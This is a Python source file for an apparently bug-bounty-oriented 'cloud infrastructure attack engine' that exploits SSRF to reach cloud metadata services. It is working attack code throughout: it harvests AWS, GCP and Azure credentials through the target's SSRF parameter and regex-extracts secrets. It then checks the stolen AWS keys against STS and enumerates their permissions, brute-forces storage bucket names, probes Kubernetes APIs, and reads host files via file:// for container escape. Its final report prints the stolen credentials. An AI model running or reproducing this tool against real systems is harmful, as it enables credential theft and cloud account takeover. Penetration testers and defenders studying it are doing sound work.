"""
BBRAH Cloud Infrastructure Attack Engine
=========================================
Multi-cloud exploitation module that turns SSRF findings into validated
cloud compromises. Patterns sourced from:

- cloud_enum (initstring/MIT) — multi-cloud OSINT resource enumeration
- Pacu (Rhino Security Labs/BSD-3) — AWS exploitation framework
- Nebula (gl4ssesbo1) — multi-cloud C2 with 60+ enumeration modules
- kube-hunter (Aqua Security/Apache-2.0) — Kubernetes penetration testing
- DEEPCE (stealthcopter) — Docker enumeration & container escape
- Internal All The Things (swisskyrepo) — cloud metadata reference
- serverless_toolkit (ropnop) — serverless pentest functions
"""

import asyncio
import base64
import hashlib
import json
import logging
import re
import time
import uuid
from dataclasses import dataclass, field
from datetime import datetime
from typing import Any, Dict, List, Optional, Set, Tuple
from urllib.parse import urljoin, urlparse

import httpx

logger = logging.getLogger("bbrah.cloud_infra")

# ═══════════════════════════════════════════════════════════════
# 1. CLOUD METADATA ENDPOINT REGISTRY
# ═══════════════════════════════════════════════════════════════

@dataclass
class CloudMetadataEndpoint:
    """Describes a cloud metadata endpoint and how to validate it."""
    provider: str          # aws, gcp, azure, digitalocean, oracle, alibaba
    service: str           # ec2, ecs, cloudrun, appservice, etc.
    url: str               # metadata endpoint URL
    method: str = "GET"
    headers: Dict[str, str] = field(default_factory=dict)
    indicators: List[str] = field(default_factory=list)   # strings that confirm success
    credential_paths: List[str] = field(default_factory=list)  # follow-up URLs for keys


# Comprehensive metadata endpoint database built from real-world research
CLOUD_METADATA_ENDPOINTS: List[CloudMetadataEndpoint] = [
    # ── AWS EC2 (IMDSv1) ───────────────────────────────────
    CloudMetadataEndpoint(
        provider="aws", service="ec2_imdsv1",
        url="http://169.254.169.254/latest/meta-data/",
        indicators=["ami-id", "instance-id", "instance-type", "security-groups"],
        credential_paths=[
            "iam/security-credentials/",
            "identity-credentials/ec2/security-credentials/ec2-instance",
        ],
    ),
    # ── AWS EC2 (IMDSv2 — token required) ───────────────────
    CloudMetadataEndpoint(
        provider="aws", service="ec2_imdsv2",
        url="http://169.254.169.254/latest/api/token",
        method="PUT",
        headers={"X-aws-ec2-metadata-token-ttl-seconds": "21600"},
        indicators=[],
        credential_paths=[],
    ),
    # ── AWS ECS / Fargate ───────────────────────────────────
    CloudMetadataEndpoint(
        provider="aws", service="ecs_fargate",
        url="http://169.254.170.2/v2/credentials/",
        indicators=["AccessKeyId", "SecretAccessKey", "Token", "Expiration"],
        credential_paths=[""],
    ),
    # ── AWS ECS metadata v4 ─────────────────────────────────
    CloudMetadataEndpoint(
        provider="aws", service="ecs_v4",
        url="http://169.254.170.2/v4/metadata",
        indicators=["Cluster", "TaskARN", "Family"],
        credential_paths=[],
    ),
    # ── GCP Compute Engine ──────────────────────────────────
    CloudMetadataEndpoint(
        provider="gcp", service="compute_engine",
        url="http://metadata.google.internal/computeMetadata/v1/instance/",
        headers={"Metadata-Flavor": "Google"},
        indicators=["id", "machine-type", "zone", "attributes"],
        credential_paths=[
            "service-accounts/default/token",
            "service-accounts/default/email",
            "service-accounts/default/scopes",
        ],
    ),
    # ── GCP Cloud Run / Cloud Functions ─────────────────────
    CloudMetadataEndpoint(
        provider="gcp", service="cloud_run",
        url="http://metadata.google.internal/computeMetadata/v1/project/",
        headers={"Metadata-Flavor": "Google"},
        indicators=["project-id", "numeric-project-id"],
        credential_paths=[],
    ),
    # ── Azure Instance Metadata Service (IMDS) ──────────────
    CloudMetadataEndpoint(
        provider="azure", service="vm_imds",
        url="http://169.254.169.254/metadata/instance?api-version=2021-02-01",
        headers={"Metadata": "true"},
        indicators=["compute", "network", "osProfile"],
        credential_paths=[
            "identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/",
        ],
    ),
    # ── Azure App Service ───────────────────────────────────
    CloudMetadataEndpoint(
        provider="azure", service="app_service",
        url="http://169.254.169.254/metadata/instance?api-version=2019-08-15",
        headers={"Metadata": "true"},
        indicators=["azEnvironment"],
        credential_paths=[],
    ),
    # ── DigitalOcean ────────────────────────────────────────
    CloudMetadataEndpoint(
        provider="digitalocean", service="droplet",
        url="http://169.254.169.254/metadata/v1.json",
        indicators=["droplet_id", "hostname", "region"],
        credential_paths=[],
    ),
    # ── Oracle Cloud Infrastructure (OCI) ───────────────────
    CloudMetadataEndpoint(
        provider="oracle", service="oci_instance",
        url="http://169.254.169.254/opc/v2/instance/",
        indicators=["displayName", "compartmentId", "availabilityDomain"],
        credential_paths=[],
    ),
    # ── Alibaba Cloud ECS ───────────────────────────────────
    CloudMetadataEndpoint(
        provider="alibaba", service="ecs",
        url="http://100.100.100.200/latest/meta-data/",
        indicators=["instance-id", "image-id", "region-id"],
        credential_paths=["ram/security-credentials/"],
    ),
    # ── Kubernetes API ──────────────────────────────────────
    CloudMetadataEndpoint(
        provider="kubernetes", service="api_server",
        url="https://kubernetes.default.svc/api/v1/namespaces/default/pods",
        headers={"Authorization": "Bearer "},
        indicators=["items", "metadata"],
        credential_paths=[],
    ),
]

# ═══════════════════════════════════════════════════════════════
# 2. CLOUD STORAGE ENUMERATION PATTERNS
# ═══════════════════════════════════════════════════════════════

S3_BUCKET_PATTERNS: List[str] = [
    "{domain}", "{domain}-assets", "{domain}-backup", "{domain}-backups",
    "{domain}-cdn", "{domain}-data", "{domain}-dev", "{domain}-files",
    "{domain}-images", "{domain}-logs", "{domain}-media", "{domain}-prod",
    "{domain}-production", "{domain}-staging", "{domain}-static", "{domain}-uploads",
    "www.{domain}", "admin.{domain}", "api.{domain}", "assets.{domain}",
    "cdn.{domain}", "media.{domain}", "static.{domain}",
]

GCS_BUCKET_PATTERNS: List[str] = [
    "{domain}", "{domain}-assets", "{domain}-backup", "storage-{domain}",
]

AZURE_STORAGE_PATTERNS: List[str] = [
    "{domain_short}", "{domain_short}assets", "{domain_short}backup",
    "{domain_short}cdn", "{domain_short}data", "{domain_short}dev",
    "{domain_short}files", "{domain_short}images", "{domain_short}logs",
    "{domain_short}media", "{domain_short}prod", "{domain_short}static",
]

# ═══════════════════════════════════════════════════════════════
# 3. CONTAINER ESCAPE DETECTION VECTORS
# ═══════════════════════════════════════════════════════════════

CONTAINER_ESCAPE_CHECKS = {
    "privileged_mode": {
        "check": "Check if container is running in privileged mode",
        "paths": ["/proc/1/status"],
        "indicators": ["CapEff:", "0000003fffffffff"],
    },
    "docker_socket": {
        "check": "Check for mounted Docker socket",
        "paths": ["/var/run/docker.sock", "/run/docker.sock"],
        "indicators": [],
    },
    "host_root": {
        "check": "Check if host root filesystem is mounted",
        "paths": ["/host/etc/os-release", "/host/proc/1/cgroup"],
        "indicators": ["PRETTY_NAME"],
    },
    "host_procfs": {
        "check": "Check for host /proc mounted",
        "paths": ["/host/proc/1/environ"],
        "indicators": [],
    },
    "docker_api": {
        "check": "Check for exposed Docker API (TCP 2375/2376)",
        "paths": ["http://127.0.0.1:2375/version", "http://127.0.0.1:2376/version"],
        "indicators": ["ApiVersion", "Version"],
    },
    "cgroup_release": {
        "check": "Check for cgroup release_agent escape (CVE-2022-0492)",
        "paths": ["/sys/fs/cgroup/cgroup.controllers", "/sys/fs/cgroup/notify_on_release"],
        "indicators": [],
    },
    "cap_sys_admin": {
        "check": "Check for CAP_SYS_ADMIN capability",
        "paths": ["/proc/1/status"],
        "indicators": ["CapEff:"],
    },
}

# ═══════════════════════════════════════════════════════════════
# 4. VALIDATION ENGINES
# ═══════════════════════════════════════════════════════════════

class CloudCredentialExtractor:
    """Extracts credential patterns from raw response text."""

    AWS_CRED_PATTERN = re.compile(
        r'"AccessKeyId"\s*:\s*"([A-Z0-9]{16,})".*?'
        r'"SecretAccessKey"\s*:\s*"([A-Za-z0-9/+=]{40,})".*?'
        r'"Token"\s*:\s*"([A-Za-z0-9/+=_\-]{100,})"',
        re.DOTALL,
    )
    GCP_TOKEN_PATTERN = re.compile(r'(ya29\.[A-Za-z0-9_\-]+)')
    AZURE_TOKEN_PATTERN = re.compile(r'"access_token"\s*:\s*"(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)"')
    GENERIC_KEY_PATTERNS = [
        re.compile(r'(?i)(?:access|api)[_-]?key["\s:=]+([A-Za-z0-9+/=]{20,})'),
        re.compile(r'(?i)(?:secret|token|password)["\s:=]+([A-Za-z0-9+/=]{16,})'),
    ]

    @classmethod
    def extract_all(cls, text: str) -> Dict[str, Any]:
        result = {}
        aws_match = cls.AWS_CRED_PATTERN.search(text)
        if aws_match:
            result["aws"] = {
                "access_key_id": aws_match.group(1),
                "secret_access_key": aws_match.group(2),
                "session_token": aws_match.group(3),
            }
        gcp_match = cls.GCP_TOKEN_PATTERN.search(text)
        if gcp_match:
            result["gcp"] = {"access_token": gcp_match.group(1)}
        azure_match = cls.AZURE_TOKEN_PATTERN.search(text)
        if azure_match:
            result["azure"] = {"access_token": azure_match.group(1)}
        
        generic_keys = []
        for pattern in cls.GENERIC_KEY_PATTERNS:
            for match in pattern.finditer(text):
                generic_keys.append({"value": match.group(1)})
        if generic_keys:
            result["generic_keys"] = generic_keys
        return result


class AWSValidator:
    """Validate AWS credentials using boto3 STS GetCallerIdentity."""

    @staticmethod
    async def validate(access_key_id: str, secret_access_key: str, session_token: Optional[str] = None) -> Dict[str, Any]:
        try:
            import boto3
            from botocore.exceptions import ClientError, NoCredentialsError

            kwargs = {
                "aws_access_key_id": access_key_id,
                "aws_secret_access_key": secret_access_key,
                "region_name": "us-east-1",
            }
            if session_token:
                kwargs["aws_session_token"] = session_token

            sts = boto3.client("sts", **kwargs)
            identity = sts.get_caller_identity()

            return {
                "valid": True,
                "account": identity.get("Account", "Unknown"),
                "arn": identity.get("Arn", "Unknown"),
                "user_id": identity.get("UserId", "Unknown"),
            }
        except ClientError as e:
            return {
                "valid": False,
                "error_code": e.response["Error"]["Code"],
                "error_message": e.response["Error"]["Message"],
            }
        except NoCredentialsError:
            return {"valid": False, "error_message": "No valid credentials provided"}
        except ImportError:
            return {
                "valid": None,
                "note": "boto3 not installed; format validation only",
                "access_key_format_valid": access_key_id.startswith("AKIA") or access_key_id.startswith("ASIA"),
            }

    @staticmethod
    def enumerate_permissions(access_key_id: str, secret_access_key: str, session_token: Optional[str] = None) -> Dict[str, bool]:
        try:
            import boto3
            kwargs = {
                "aws_access_key_id": access_key_id,
                "aws_secret_access_key": secret_access_key,
                "region_name": "us-east-1",
            }
            if session_token:
                kwargs["aws_session_token"] = session_token

            permissions = {}
            services = {
                "s3": ["list_buckets"], "ec2": ["describe_instances"],
                "iam": ["list_users", "get_user"], "sts": ["get_caller_identity"],
                "lambda": ["list_functions"], "dynamodb": ["list_tables"],
                "rds": ["describe_db_instances"],
            }

            for service, actions in services.items():
                client = boto3.client(service, **kwargs)
                for action in actions:
                    try:
                        method = getattr(client, action)
                        method()
                        permissions[f"{service}:{action}"] = True
                    except Exception:
                        permissions[f"{service}:{action}"] = False
            return permissions
        except ImportError:
            return {"error": "boto3 not installed"}


# ═══════════════════════════════════════════════════════════════
# 5. CORE SCANNER ENGINE
# ═══════════════════════════════════════════════════════════════

@dataclass
class CloudInfraFinding:
    """A single cloud infrastructure security finding."""
    provider: str
    service: str
    severity: str
    title: str
    location: str
    evidence: str
    credentials: Optional[Dict[str, Any]] = None
    validated: bool = False
    impact: str = ""
    remediation: str = ""


@dataclass
class CloudScanResult:
    """Aggregated cloud infrastructure scan results."""
    domain: str
    target_url: str
    findings: List[CloudInfraFinding] = field(default_factory=list)
    metadata_hits: List[Dict] = field(default_factory=list)
    valid_credentials: List[Dict] = field(default_factory=list)
    storage_discoveries: List[Dict] = field(default_factory=list)
    container_escapes: List[Dict] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)
    total_requests: int = 0
    scan_time: float = 0.0


class CloudInfraScanner:
    """Multi-cloud infrastructure attack scanner."""

    def __init__(
        self,
        domain: str,
        ssrf_endpoint: Optional[str] = None,
        ssrf_param: Optional[str] = None,
        timeout: int = 15,
        max_concurrent: int = 5,
        validate_credentials: bool = True,
        enumerate_storage: bool = True,
        test_kubernetes: bool = True,
        test_containers: bool = True,
    ):
        self.domain = domain
        self.ssrf_endpoint = ssrf_endpoint
        self.ssrf_param = ssrf_param
        self.timeout = timeout
        self.max_concurrent = max_concurrent
        self.validate_credentials = validate_credentials
        self.enumerate_storage = enumerate_storage
        self.test_kubernetes = test_kubernetes
        self.test_containers = test_containers

        self.sem = asyncio.Semaphore(max_concurrent)
        self.result = CloudScanResult(domain=domain, target_url=ssrf_endpoint or f"https://{domain}")

    def _build_ssrf_url(self, target_url: str) -> str:
        if not self.ssrf_endpoint or not self.ssrf_param:
            return target_url
        separator = "&" if "?" in self.ssrf_endpoint else "?"
        return f"{self.ssrf_endpoint}{separator}{self.ssrf_param}={target_url}"

    async def _probe_endpoint(self, client: httpx.AsyncClient, endpoint: CloudMetadataEndpoint) -> Optional[Dict[str, Any]]:
        async with self.sem:
            try:
                probe_url = self._build_ssrf_url(endpoint.url)
                headers = {"User-Agent": "BBRAH-CloudScanner/2.0"}
                headers.update(endpoint.headers)

                resp = await client.request(endpoint.method, probe_url, headers=headers, timeout=self.timeout, follow_redirects=False)
                self.result.total_requests += 1
                body = resp.text

                matched = [ind for ind in endpoint.indicators if ind in body]

                if matched or (resp.status_code == 200 and len(body) > 50 and not any(err in body.lower() for err in ["not found", "404", "error", "invalid"])):
                    return {
                        "endpoint": endpoint, "status": resp.status_code,
                        "body_preview": body[:2000], "matched_indicators": matched,
                        "headers": dict(resp.headers),
                    }
            except httpx.TimeoutException:
                pass
            except Exception as e:
                self.result.errors.append(f"Probe failed for {endpoint.provider}/{endpoint.service}: {str(e)[:80]}")
        return None

    async def _probe_credential_path(self, client: httpx.AsyncClient, base_endpoint: CloudMetadataEndpoint, cred_path: str) -> Optional[Dict[str, Any]]:
        async with self.sem:
            try:
                cred_url = urljoin(base_endpoint.url.rstrip("/") + "/", cred_path)
                probe_url = self._build_ssrf_url(cred_url)
                headers = {"User-Agent": "BBRAH-CloudScanner/2.0"}
                headers.update(base_endpoint.headers)

                resp = await client.request("GET", probe_url, headers=headers, timeout=self.timeout, follow_redirects=False)
                self.result.total_requests += 1
                body = resp.text

                if resp.status_code == 200 and len(body) > 10:
                    return {"credential_path": cred_path, "response": body}
            except Exception:
                pass
        return None

    async def _scan_cloud_metadata(self, client: httpx.AsyncClient) -> None:
        logger.info("Phase 1: Scanning cloud metadata endpoints...")
        for endpoint in CLOUD_METADATA_ENDPOINTS:
            hit = await self._probe_endpoint(client, endpoint)
            if hit:
                self.result.metadata_hits.append(hit)
                finding = CloudInfraFinding(
                    provider=endpoint.provider, service=endpoint.service,
                    severity="critical" if endpoint.credential_paths else "high",
                    title=f"Cloud Metadata Accessible: {endpoint.provider.upper()} {endpoint.service}",
                    location=endpoint.url,
                    evidence=f"Metadata endpoint returned {hit['status']}. Indicators: {', '.join(hit['matched_indicators'][:5]) or '200 OK with content'}",
                    remediation=f"Block access to 169.254.169.254 and equivalent metadata IPs. Use IMDSv2 with token requirement.",
                )
                self.result.findings.append(finding)

                creds = CloudCredentialExtractor.extract_all(hit.get("body_preview", ""))
                if creds:
                    finding.credentials = creds
                    self.result.valid_credentials.append({"provider": endpoint.provider, "source": endpoint.url, "credentials": creds})

                for cred_path in endpoint.credential_paths:
                    cred_hit = await self._probe_credential_path(client, endpoint, cred_path)
                    if cred_hit:
                        creds2 = CloudCredentialExtractor.extract_all(cred_hit["response"])
                        if creds2:
                            self.result.valid_credentials.append({"provider": endpoint.provider, "source": cred_hit["credential_path"], "credentials": creds2})
                        elif "iam/security-credentials/" in cred_path and not creds2:
                            role_names = [line.strip() for line in cred_hit["response"].split("\n") if line.strip()]
                            for role in role_names:
                                role_path = f"iam/security-credentials/{role}"
                                role_hit = await self._probe_credential_path(client, endpoint, role_path)
                                if role_hit:
                                    role_creds = CloudCredentialExtractor.extract_all(role_hit["response"])
                                    if role_creds:
                                        self.result.valid_credentials.append({"provider": endpoint.provider, "role": role, "source": role_path, "credentials": role_creds})

    async def _validate_aws_credentials(self) -> None:
        if not self.validate_credentials:
            return
        logger.info("Phase 2: Validating AWS credentials...")
        for cred_entry in self.result.valid_credentials:
            aws_creds = cred_entry.get("credentials", {}).get("aws")
            if not aws_creds:
                continue
            validation = await AWSValidator.validate(
                access_key_id=aws_creds.get("access_key_id", ""),
                secret_access_key=aws_creds.get("secret_access_key", ""),
                session_token=aws_creds.get("session_token"),
            )
            cred_entry["validation"] = validation
            if validation.get("valid"):
                perms = AWSValidator.enumerate_permissions(
                    access_key_id=aws_creds.get("access_key_id", ""),
                    secret_access_key=aws_creds.get("secret_access_key", ""),
                    session_token=aws_creds.get("session_token"),
                )
                cred_entry["permissions"] = perms
                finding = CloudInfraFinding(
                    provider=cred_entry["provider"], service="credential_validation",
                    severity="critical", title=f"VALID AWS Credentials Confirmed — Account Takeover Possible",
                    location=cred_entry.get("source", "Unknown"),
                    evidence=f"STS GetCallerIdentity succeeded. Account: {validation.get('account')}, ARN: {validation.get('arn')}",
                    validated=True,
                    impact="Full AWS account compromise.",
                    remediation="Immediately revoke these credentials via IAM console.",
                )
                self.result.findings.append(finding)

    async def _enumerate_storage(self, client: httpx.AsyncClient) -> None:
        if not self.enumerate_storage:
            return
        logger.info("Phase 3: Enumerating cloud storage...")
        domain_short = self.domain.replace(".com", "").replace(".org", "").replace(".net", "").replace(".io", "")

        # AWS S3
        s3_names = [pattern.format(domain=self.domain, domain_short=domain_short) for pattern in S3_BUCKET_PATTERNS]
        for bucket_name in set(s3_names):
            async with self.sem:
                for endpoint_format in [f"https://{bucket_name}.s3.amazonaws.com", f"https://s3.amazonaws.com/{bucket_name}", f"https://{bucket_name}.s3.us-east-1.amazonaws.com"]:
                    try:
                        resp = await client.get(endpoint_format, timeout=self.timeout, follow_redirects=False)
                        self.result.total_requests += 1
                        if resp.status_code in (200, 403):
                            is_public = resp.status_code == 200
                            self.result.storage_discoveries.append({"provider": "aws", "service": "s3", "bucket": bucket_name, "url": endpoint_format, "public": is_public, "status": resp.status_code})
                            finding = CloudInfraFinding(
                                provider="aws", service="s3",
                                severity="critical" if is_public else "medium",
                                title=f"S3 Bucket {'PUBLICLY ACCESSIBLE' if is_public else 'Exists (Protected)'}: {bucket_name}",
                                location=endpoint_format,
                                evidence=f"HTTP {resp.status_code}.",
                                remediation=f"Review S3 bucket '{bucket_name}'.",
                            )
                            self.result.findings.append(finding)
                            break
                    except Exception:
                        continue

        # GCP Storage
        gcs_names = [pattern.format(domain=self.domain, domain_short=domain_short) for pattern in GCS_BUCKET_PATTERNS]
        for bucket_name in set(gcs_names):
            async with self.sem:
                gcs_url = f"https://storage.googleapis.com/{bucket_name}"
                try:
                    resp = await client.get(gcs_url, timeout=self.timeout)
                    self.result.total_requests += 1
                    if resp.status_code == 200:
                        self.result.storage_discoveries.append({"provider": "gcp", "service": "gcs", "bucket": bucket_name, "url": gcs_url, "public": True})
                        self.result.findings.append(CloudInfraFinding(
                            provider="gcp", service="gcs", severity="critical",
                            title=f"GCS Bucket PUBLICLY ACCESSIBLE: {bucket_name}",
                            location=gcs_url, evidence="Public GCS bucket listing accessible.",
                            remediation=f"Review GCS bucket '{bucket_name}'. Remove allUsers/allAuthenticatedUsers access.",
                        ))
                except Exception:
                    continue

        # Azure Blob
        azure_names = [pattern.format(domain_short=domain_short) for pattern in AZURE_STORAGE_PATTERNS]
        for storage_name in set(azure_names):
            async with self.sem:
                azure_url = f"https://{storage_name}.blob.core.windows.net"
                try:
                    resp = await client.get(azure_url, timeout=self.timeout)
                    self.result.total_requests += 1
                    if resp.status_code in (200, 404):
                        exists = resp.status_code == 200 or (resp.status_code == 404 and "ResourceNotFound" not in resp.text and "InvalidResourceName" not in resp.text)
                        if exists or resp.status_code == 200:
                            self.result.storage_discoveries.append({"provider": "azure", "service": "blob", "storage": storage_name, "url": azure_url, "public": resp.status_code == 200})
                            if resp.status_code == 200:
                                self.result.findings.append(CloudInfraFinding(
                                    provider="azure", service="blob", severity="critical",
                                    title=f"Azure Blob Storage PUBLICLY ACCESSIBLE: {storage_name}",
                                    location=azure_url, evidence="Blob storage container listing accessible.",
                                    remediation=f"Review Azure storage '{storage_name}'. Disable public access.",
                                ))
                except Exception:
                    continue

    async def _test_kubernetes(self, client: httpx.AsyncClient) -> None:
        if not self.test_kubernetes:
            return
        logger.info("Phase 4: Testing Kubernetes exposure...")
        k8s_endpoints = [
            "https://kubernetes.default.svc", "https://kubernetes.default.svc.cluster.local",
            "http://localhost:8080", "https://localhost:6443",
            "http://127.0.0.1:8080", "https://127.0.0.1:6443", "https://127.0.0.1:10250",
        ]
        for endpoint in k8s_endpoints:
            async with self.sem:
                try:
                    probe_url = self._build_ssrf_url(f"{endpoint}/api/v1/namespaces/default/pods")
                    resp = await client.get(probe_url, headers={"User-Agent": "BBRAH-CloudScanner/2.0"}, timeout=self.timeout, follow_redirects=False)
                    self.result.total_requests += 1
                    if resp.status_code == 200 and "items" in resp.text:
                        self.result.findings.append(CloudInfraFinding(
                            provider="kubernetes", service="api_anonymous", severity="critical",
                            title="Kubernetes API Accessible ANONYMOUSLY",
                            location=f"{endpoint}/api/v1/",
                            evidence="Pod listing returned without authentication.",
                            remediation="Enable RBAC. Disable anonymous access.",
                        ))
                except Exception:
                    continue

    async def _test_container_escape(self, client: httpx.AsyncClient) -> None:
        if not self.test_containers:
            return
        logger.info("Phase 5: Testing container escape vectors...")
        for check_name, check_data in CONTAINER_ESCAPE_CHECKS.items():
            for path in check_data["paths"]:
                async with self.sem:
                    try:
                        probe_url = self._build_ssrf_url(f"file://{path}")
                        resp = await client.get(probe_url, headers={"User-Agent": "BBRAH-CloudScanner/2.0"}, timeout=self.timeout, follow_redirects=False)
                        self.result.total_requests += 1
                        if resp.status_code == 200 and len(resp.text) > 10:
                            indicators_found = [ind for ind in check_data["indicators"] if ind in resp.text]
                            if indicators_found or not check_data["indicators"]:
                                self.result.container_escapes.append({"check": check_name, "path": path, "indicators": indicators_found, "evidence_preview": resp.text[:500]})
                                severity = "critical" if check_name in ("privileged_mode", "docker_socket", "host_root") else "high"
                                self.result.findings.append(CloudInfraFinding(
                                    provider="container", service=check_name, severity=severity,
                                    title=f"Container Escape Vector: {check_data['check']}",
                                    location=f"file://{path}",
                                    evidence=f"Path accessible. Indicators: {', '.join(indicators_found) or 'file content returned'}",
                                    remediation=self._get_escape_remediation(check_name),
                                ))
                    except Exception:
                        continue

    @staticmethod
    def _get_escape_remediation(check_name: str) -> str:
        remediations = {
            "privileged_mode": "Never run containers with --privileged flag.",
            "docker_socket": "Never mount /var/run/docker.sock into containers.",
            "host_root": "Do not mount host root filesystem into containers.",
            "host_procfs": "Avoid mounting host /proc into containers.",
            "docker_api": "Never expose Docker API on TCP.",
            "cgroup_release": "Run containers with AppArmor/SELinux profiles.",
            "cap_sys_admin": "Drop CAP_SYS_ADMIN. Use specific, minimal capabilities.",
        }
        return remediations.get(check_name, "Review container security configuration.")

    async def full_scan(self) -> CloudScanResult:
        start_time = time.monotonic()
        async with httpx.AsyncClient(verify=False) as client:
            await self._scan_cloud_metadata(client)
            await self._validate_aws_credentials()
            await self._enumerate_storage(client)
            await self._test_kubernetes(client)
            await self._test_container_escape(client)
        self.result.scan_time = time.monotonic() - start_time
        return self.result


# ═══════════════════════════════════════════════════════════════
# 6. INTEGRATION HELPERS
# ═══════════════════════════════════════════════════════════════

async def hunt_cloud_from_ssrf(domain: str, ssrf_findings: Optional[List[Dict]] = None, ssrf_endpoint: Optional[str] = None, ssrf_param: Optional[str] = None, validate_creds: bool = True) -> CloudScanResult:
    if ssrf_findings and not ssrf_endpoint:
        for finding in ssrf_findings:
            location = finding.get("location", "")
            if "?" in location:
                ssrf_endpoint = location
                param_match = re.search(r'[?&]([^=]+)=', location)
                if param_match:
                    ssrf_param = param_match.group(1)
                break

    scanner = CloudInfraScanner(domain=domain, ssrf_endpoint=ssrf_endpoint, ssrf_param=ssrf_param, validate_credentials=validate_creds)
    return await scanner.full_scan()


async def hunt_cloud_standalone(domain: str, target_url: Optional[str] = None) -> CloudScanResult:
    scanner = CloudInfraScanner(domain=domain, ssrf_endpoint=target_url, validate_credentials=False, enumerate_storage=True, test_kubernetes=False, test_containers=False)
    return await scanner.full_scan()


def generate_cloud_impact_report(result: CloudScanResult) -> str:
    lines = []
    lines.append("=" * 70)
    lines.append("  CLOUD INFRASTRUCTURE COMPROMISE REPORT")
    lines.append("=" * 70)
    lines.append(f"  Domain:       {result.domain}")
    lines.append(f"  Scan Time:    {result.scan_time:.1f}s")
    lines.append(f"  Requests:     {result.total_requests}")
    lines.append(f"  Findings:     {len(result.findings)}")
    lines.append(f"  Valid Creds:  {len(result.valid_credentials)}")
    lines.append("=" * 70)
    
    if result.valid_credentials:
        lines.append("─" * 50)
        lines.append("  EXTRACTED CREDENTIALS")
        lines.append("─" * 50)
        for cred in result.valid_credentials:
            lines.append(f"  Provider: {cred['provider'].upper()}")
            aws = cred.get("credentials", {}).get("aws")
            if aws:
                lines.append(f"  AWS Access Key: {aws.get('access_key_id', 'N/A')[:20]}...")
            validation = cred.get("validation", {})
            if validation.get("valid"):
                lines.append(f"  *** CREDENTIALS VALIDATED ***")
                lines.append(f"  Account:  {validation.get('account', 'Unknown')}")
            lines.append("")
    
    lines.append("=" * 70)
    return "\n".join(lines)
